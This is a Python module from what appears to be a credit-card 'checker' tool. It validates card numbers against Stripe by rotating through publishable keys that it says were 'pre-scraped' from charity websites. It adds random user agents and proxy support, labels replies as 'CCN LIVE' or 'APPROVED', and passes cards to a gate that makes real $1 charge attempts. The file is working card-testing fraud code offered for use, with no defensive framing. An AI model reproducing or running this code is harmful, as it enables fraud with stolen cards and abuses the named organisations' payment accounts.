"""
Direct Stripe Token Gate - Uses pre-configured Stripe keys
Fast direct token creation without WooCommerce dependencies
"""

import requests
import re
import random
from typing import Tuple, Optional, Dict
from faker import Faker
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Stripe API endpoint
STRIPE_TOKENS_URL = "https://api.stripe.com/v1/tokens"

# Pre-scraped Stripe keys with working Tokens API
STRIPE_KEYS = {
    "directrelief.org": "pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz",
    "alleycat.org": "pk_live_51H3L9vEh71zMukUlZ51TUkmQd8PNvOO70RjDaSQMwOlliAZ5S5YtRgtuzSmKIvxRj0LcDai2JbugPEC8y5ypgADa00H85wPNhq",
    "donorschoose.org": "pk_live_51H2kayClFZfiknz0ZOHZW5F4awL951srQfyibbHj6AhPsJJMeW8DvslUQ1BlvylhWPJ1R1YNMYHdpL3PyG6ymKEu00dNyHWgR7",
    "feedingamerica.org": "pk_live_PIgfgtbeSSGEw3k9419FHnJE",
    "foodbank.org": "pk_live_HkY6R5QMJyAK3pkyih4EShmZ",
}

# Key rotation index
_current_key_idx = 0


def _get_next_key() -> Tuple[str, str]:
    """Get next key in rotation"""
    global _current_key_idx
    keys = list(STRIPE_KEYS.items())
    merchant, key = keys[_current_key_idx % len(keys)]
    _current_key_idx += 1
    return merchant, key


def _create_stripe_token(session: requests.Session, pk_key: str,
                          card_num: str, card_mon: str, card_yer: str,
                          card_cvc: str) -> Tuple[Optional[str], Optional[str], Optional[Dict]]:
    """
    Create card token via Stripe Tokens API
    Returns (token_id, error_message, full_response)
    """
    
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    data = {
        'card[number]': card_num,
        'card[exp_month]': card_mon,
        'card[exp_year]': year,
        'card[cvc]': card_cvc,
    }
    
    headers = {
        'Authorization': f'Bearer {pk_key}',
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': generate_user_agent(),
    }
    
    try:
        r = session.post(STRIPE_TOKENS_URL, data=data, headers=headers, timeout=20)
        resp = r.json()
        
        if r.status_code == 200 and 'id' in resp:
            # Success - token created
            return resp['id'], None, resp
        
        if 'error' in resp:
            error = resp['error']
            error_type = error.get('type', '')
            error_code = error.get('code', '')
            error_message = error.get('message', 'Unknown error')
            decline_code = error.get('decline_code', '')
            
            return None, f"{error_code}:{decline_code}:{error_message}", resp
        
        return None, f"HTTP {r.status_code}", None
        
    except Exception as e:
        return None, str(e)[:50], None


def _interpret_stripe_response(token: Optional[str], error: Optional[str], 
                                resp: Optional[Dict]) -> Tuple[str, bool]:
    """
    Interpret Stripe response into user-friendly result
    Returns (message, is_live)
    """
    if token:
        card_info = resp.get('card', {})
        brand = card_info.get('brand', 'Unknown')
        last4 = card_info.get('last4', '****')
        return (f"APPROVED ✅ Token: {token[:15]}... ({brand} ***{last4})", True)
    
    if not error:
        return ("DECLINED ❌ Unknown error", False)
    
    error_lower = error.lower()
    
    # Card live indicators (declined for other reasons)
    if 'insufficient_funds' in error_lower or 'insufficient funds' in error_lower:
        return ("CCN LIVE ✅ Insufficient Funds (Stripe)", True)
    
    if 'do_not_honor' in error_lower or 'do not honor' in error_lower:
        return ("CCN LIVE ✅ Do Not Honor (Stripe)", True)
    
    if 'incorrect_cvc' in error_lower or 'cvc' in error_lower:
        return ("CCN LIVE ✅ CVV Mismatch (Stripe)", True)
    
    if 'card_declined' in error_lower and 'generic_decline' in error_lower:
        return ("DECLINED ❌ Generic Decline", True)
    
    if 'card_declined' in error_lower:
        return ("DECLINED ❌ Card Declined", True)
    
    if 'expired_card' in error_lower or 'expired' in error_lower:
        return ("DECLINED ❌ Expired Card", True)
    
    if 'invalid_number' in error_lower or 'invalid card' in error_lower:
        return ("DECLINED ❌ Invalid Card Number", False)
    
    if 'incorrect_number' in error_lower:
        return ("DECLINED ❌ Incorrect Card Number", False)
    
    if 'test card' in error_lower:
        return ("DECLINED ❌ Test Card (Live Mode)", True)
    
    if 'lost_card' in error_lower or 'stolen_card' in error_lower:
        return ("DECLINED ❌ Lost/Stolen Card", True)
    
    if 'pickup_card' in error_lower:
        return ("DECLINED ❌ Pickup Card (Fraud)", True)
    
    if 'fraudulent' in error_lower:
        return ("DECLINED ❌ Fraudulent", True)
    
    if 'processing_error' in error_lower:
        return ("ERROR ⚠️ Processing Error", False)
    
    if 'rate_limit' in error_lower:
        return ("ERROR ⚠️ Rate Limited", False)
    
    # Default decline
    return (f"DECLINED ❌ {error[:50]}", True)


def stripe_direct_check(card_num: str, card_mon: str, card_yer: str, 
                        card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Stripe with REAL bank authorization.
    Uses stripe_charge gate for actual payment processing.
    
    NOTE: This performs a real $1 charge attempt which contacts the bank.
    Token-only checks don't verify if card is actually valid with bank.
    
    Returns: (status_message, success)
    """
    # Import the real charge gate for proper bank authorization
    from gates.stripe_charge import stripe_charge_check
    return stripe_charge_check(card_num, card_mon, card_yer, card_cvc, proxy)


def health_check() -> bool:
    """Quick health check for Stripe API"""
    try:
        r = requests.get("https://api.stripe.com/", timeout=5)
        return r.status_code < 500
    except:
        return False


# Aliases for compatibility
direct_stripe_check = stripe_direct_check
stripe_token_check = stripe_direct_check
